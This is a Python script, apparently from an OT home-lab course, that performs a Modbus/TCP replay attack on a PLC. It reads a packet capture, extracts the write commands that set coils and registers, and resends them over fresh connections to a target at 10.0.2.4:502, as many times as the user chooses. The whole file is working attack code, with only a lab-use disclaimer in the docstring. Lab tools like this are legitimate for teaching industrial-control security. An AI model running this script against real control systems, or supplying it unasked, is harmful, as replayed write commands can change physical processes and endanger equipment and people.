#!/usr/bin/env python3
"""
OT LAB - Modbus Replay Attack (Chapter 4)
==========================================

Educational / home-lab tool. For use ONLY against the local OT lab you own.

Idea
----
Modbus/TCP has no authentication and no anti-replay protection. An attacker who
can sniff the wire does not even need to understand the protocol: it is enough
to *capture* a legitimate command frame and *resend* the same bytes later.

This script does exactly that:
  1. Reads a .pcap captured with tcpdump/Wireshark.
  2. Finds the Modbus/TCP write frames sent to the PLC (function code 5 = Write
     Single Coil, 6 = Write Single Register), excluding your own live attacks if
     you filtered the capture.
  3. Replays the captured application bytes over a brand-new TCP connection to
     the PLC, re-issuing the exact same command.

The only thing we rewrite is the MBAP Transaction Identifier (first 2 bytes),
because a server may ignore a reply whose transaction id it never issued. The
Modbus PDU itself (function code + data) is replayed byte-for-byte from the
capture — this is a true replay, not a regenerated request.

Usage
-----
    python3 src/replay_attack.py capture.pcap
    python3 src/replay_attack.py capture.pcap --target 10.0.2.4 --port 502
    python3 src/replay_attack.py capture.pcap --repeat 20 --delay 0.3

Requirements
------------
    pip install scapy        # pcap parsing (already present on Kali)
"""

import argparse
import socket
import sys
import time

try:
    from scapy.all import rdpcap, TCP, Raw
except ImportError:
    sys.exit("scapy is required: install with 'sudo apt install python3-scapy' "
             "or 'pip install scapy'")

# Modbus function codes that WRITE to the PLC (the interesting ones to replay)
WRITE_FUNCTION_CODES = {
    5: "Write Single Coil",
    6: "Write Single Register",
    15: "Write Multiple Coils",
    16: "Write Multiple Registers",
}


def extract_modbus_writes(pcap_path, server_port):
    """Return the raw Modbus/TCP ADU bytes of every write frame in the pcap."""
    packets = rdpcap(pcap_path)
    frames = []
    for pkt in packets:
        if not pkt.haslayer(TCP) or not pkt.haslayer(Raw):
            continue
        # Only packets heading TO the Modbus server port (requests, not replies)
        if pkt[TCP].dport != server_port:
            continue
        payload = bytes(pkt[Raw].load)
        # Modbus/TCP ADU = MBAP header (7 bytes) + PDU. Function code is byte 7.
        if len(payload) < 8:
            continue
        func = payload[7]
        if func in WRITE_FUNCTION_CODES:
            frames.append((func, payload))
    return frames


def replay(target, port, frames, repeat, delay):
    """Resend each captured write frame over fresh TCP connections."""
    if not frames:
        print("[!] No Modbus write frames (func 5/6/15/16) found in the capture.")
        print("    Make sure you captured a real HMI write, or lower the filter.")
        return

    print(f"[*] {len(frames)} captured write frame(s) ready to replay "
          f"-> {target}:{port}")
    for func, _ in frames:
        print(f"      - Func {func}: {WRITE_FUNCTION_CODES[func]}")
    print(f"[*] Replaying each frame {repeat} time(s), {delay}s apart.\n")

    txn = 0
    for round_no in range(1, repeat + 1):
        for func, adu in frames:
            txn = (txn + 1) & 0xFFFF
            # Rewrite only the 2-byte MBAP Transaction Identifier; keep the rest
            frame = txn.to_bytes(2, "big") + adu[2:]
            try:
                with socket.create_connection((target, port), timeout=3) as s:
                    s.sendall(frame)
                    try:
                        s.recv(256)  # drain the PLC's reply, if any
                    except socket.timeout:
                        pass
                print(f"  [round {round_no}] replayed Func {func} "
                      f"({WRITE_FUNCTION_CODES[func]})")
            except OSError as e:
                print(f"  [round {round_no}] connection to {target}:{port} "
                      f"failed: {e}")
                return
            time.sleep(delay)

    print("\n[+] Replay finished.")


def main():
    ap = argparse.ArgumentParser(
        description="Modbus/TCP replay attack for the OT home lab.")
    ap.add_argument("pcap", help="capture file (.pcap/.pcapng) with the HMI write")
    ap.add_argument("--target", default="10.0.2.4", help="PLC IP (default 10.0.2.4)")
    ap.add_argument("--port", type=int, default=502, help="Modbus port (default 502)")
    ap.add_argument("--repeat", type=int, default=10,
                    help="how many times to replay the sequence (default 10)")
    ap.add_argument("--delay", type=float, default=0.3,
                    help="seconds between frames (default 0.3)")
    args = ap.parse_args()

    frames = extract_modbus_writes(args.pcap, args.port)
    replay(args.target, args.port, frames, args.repeat, args.delay)


if __name__ == "__main__":
    main()
